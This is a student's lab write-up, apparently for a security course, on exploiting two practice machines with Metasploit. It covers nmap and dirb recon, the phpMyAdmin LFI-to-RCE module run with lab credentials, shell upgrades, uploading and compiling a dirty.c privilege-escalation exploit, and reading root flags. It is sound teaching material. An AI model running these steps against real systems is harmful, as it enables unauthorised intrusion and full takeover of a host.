Table of Contents:
* Intro
  * [Overview and Goals](#overview-and-goals)
* Technical Content
  * [MetaSploit Tutorial](#metasploit-tutorial)
  * [Nancurunir Example](#nancurunir-example)
* Conclusion
  * [Troubleshooting](#troubleshooting)
  * [Reflection](#reflection)
***
#### Overview and Goals
I revisited two previous labs and exploited them using exploits found in the MetaSploit Framework. I did this in preperation for the next module, the final for this class, in which MetaSploit will be a valuable resources for exploiting my chosen targets. I followed a MetaSploit tutorial for Cupcake and then used my skills to exploit Nancurinir using the framework. I also seek to compare hand-crafted exploits with the MetaSploit framework.
***
#### Metasploit Tutorial
* 1. Recon
  * ping target
  * `nmap -sS -vvv [target]` to do a TCP stealth scan (3 levels of verbosity)
  * `nmap -sC -sV [target] -p [port1],[port2]` to do a more in-depth scan of found ports
  * `curl http://[IP]` to manually investigate if port 80 is found
  * `dirb http://[IP] -r` use dirb without recursion to find more web pages to curl
* 2. Finding Exploits
  * use Google or ExploitDB to look up information on vulnerabilities for versions found 
  * `find /usr/share/metasploit-framework/modules/ | grep [service]`
* 3. Starting MetaSploit
  * `msfconsole`
  * `use exploit/multi/[path of exploit]`
  * `options`
  * `set [OPTION] [value]`
  * `exploit`
  * `sessions 1`
  * `shell`
  * `python[3] -c 'import pty; pty.spawn("/bin/bash")'`
* 4. Escalation Files
  * (new terminal window)
  * `find /usr/share/exploitdb/exploits/ [number]`
  * `searchploit [number]`
  * (metasploit)
  * `upload /home/champuser/[number].c` /tmp/dirty.c`
  * `shell`
  * `python[3] -c 'import pty; pty.spawn("/bin/bash")'`
  * `ls`
  * `gcc dirty.c -o exploit -lcrypt -lpthread`
  * `chmod +x exploit`
  * `./exploit`
***
#### Nancurinir Example
* 1. Recon
  * `nslookup nancurunir.shire.org 10.0.5.22`
    * <img width="575" height="194" alt="image" src="https://github.com/user-attachments/assets/19b6048c-cb60-42b5-95e8-a5eaeb537c1f" />
  * `nmap -sS -vvv 10.0.5.28`
    * <img width="619" height="302" alt="image" src="https://github.com/user-attachments/assets/2132ab8c-b376-483b-aa60-c35824ffbecb" />
  * `nmap -sC -sV 10.0.5.28 -p 80`
    * <img width="619" height="177" alt="image" src="https://github.com/user-attachments/assets/6d6a2e75-5a88-4198-8eed-745f726a2edf" />
  * `curl http:/10.0.5.28`
    * <img width="775" height="165" alt="image" src="https://github.com/user-attachments/assets/0b413b6f-0c01-48d2-b4a7-efc0a33b9ec7" />
  * `dirb http://[IP] -r` use dirb without recursion to find more web pages to curl
    * <img width="544" height="505" alt="image" src="https://github.com/user-attachments/assets/1a91d4fc-77d9-45ea-afa7-505a8519eefd" />
  * `curl 10.0.5.28/phpmyadmin`
    * <img width="773" height="215" alt="image" src="https://github.com/user-attachments/assets/bcd74e48-8636-4397-a605-065e21d85c61" />
* 2. Finding Exploits 
  * ExploitDB
    * <img width="778" height="466" alt="image" src="https://github.com/user-attachments/assets/05dd38fb-d84d-4d91-aea9-dbf001002f85" />
  * `find /usr/share/metasploit-framework/modules | grep "phpmyadmin"`
    * <img width="777" height="153" alt="image" src="https://github.com/user-attachments/assets/bdb376fd-42a2-4f73-a1dd-ac6adf4f378b" />
* 3. Starting MetaSploit
  * `msfconsole`
    * <img width="774" height="508" alt="image" src="https://github.com/user-attachments/assets/13baea57-7d4e-4e96-8595-41cac6427d63" />
  * `use exploit/multi/http/phpmyadmin_lfi_rce.rb`
    * <img width="776" height="383" alt="image" src="https://github.com/user-attachments/assets/e5dc2f5b-bbfc-4067-9ebd-ffff181b1689" />
  * `options`
  * `set RHOSTS 10.0.5.28`
    * <img width="682" height="41" alt="image" src="https://github.com/user-attachments/assets/6ad28745-f515-4a7a-a721-4b0869189483" />
  * `set LPORT 443`
  * `set USERNAME gandalf`
  * `set PASSWORD shallnotpass`
    * <img width="731" height="82" alt="image" src="https://github.com/user-attachments/assets/fbd3e0fe-408a-4cce-9d06-899c878a7c42" />
  * `exploit`
    * <img width="775" height="61" alt="image" src="https://github.com/user-attachments/assets/2c3d1c0f-b2a7-4fc0-bc8f-e8525ff79d7e" />
  * `sessions 1`
  * `getuid`
    * <img width="380" height="80" alt="image" src="https://github.com/user-attachments/assets/c34cbd25-95f2-4d53-a639-de3bd082fbee" />
  * `shell`
  * `python3 -c 'import pty; pty.spawn("/bin/bash")'`
    * <img width="494" height="119" alt="image" src="https://github.com/user-attachments/assets/432bf94f-5dbc-4a88-bfa5-256ae23eb597" />
  * `su gandalf`
  * `python3 -c 'import pty; pty.spawn("/bin/bash")'`
    * <img width="545" height="140" alt="image" src="https://github.com/user-attachments/assets/21c41b40-9eef-4c74-991a-1c0b0b038ee6" />
  * `cd`
  * `cat user-flag.txt`
    * <img width="464" height="97" alt="image" src="https://github.com/user-attachments/assets/7dad5740-1dd8-4ea7-a29a-7f823394b5c5" />

    * <img width="407" height="57" alt="image" src="https://github.com/user-attachments/assets/26765b9b-bd50-46d0-a4a1-8a0cc9626575" />

  * `sudo su`
    * <img width="459" height="120" alt="image" src="https://github.com/user-attachments/assets/cf0470aa-6d25-4ee0-85a9-181c26caf916" />
  * `cd`
  * `cat root-flag.txt`
    * <img width="452" height="157" alt="image" src="https://github.com/user-attachments/assets/5f834d83-fa59-44c7-83fe-876fea9756f8" />
***
#### Troubleshooting
* No big troubleshooting. Had to type the python command many times after messing it up many times. Had to mess with some MetaSploit options such as understanding that I needed a username and password to access phpMyAdmin.
***
#### Reflection
* Hand-crafted Exploits: Good for getting information and more exploratory approaches. A lot of options with a lot of different things to try. Can be more time-intensive.
* MetaSploit: Less hands-on and less options to try. Less time-intensive and many resources to draw one. Some prerequisites needed such as recon.